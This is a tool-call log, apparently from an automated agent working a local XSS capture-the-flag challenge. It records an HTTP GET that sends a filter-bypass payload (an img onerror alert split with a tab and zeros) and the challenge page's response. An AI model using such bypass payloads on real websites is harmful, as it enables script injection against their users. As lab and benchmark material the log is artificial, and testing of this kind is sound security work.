# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: bypass_tab_separator_img_onerr
- **Call ID**: 3IdS76zWzHK2cWzuZa7yaUojM9I

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: "name=<img src=x onerror=al\t00000000000000000000000000000000ert('XSS')>"
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32785/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/page)
[info] request packet (263 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dal%0900000000000000000000000000000000ert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32785 is open
[info] dns: 265ns, connect: 237.959µs, server: 199.408047ms, total: 200.419613ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-3564431771.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 12:26:22 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
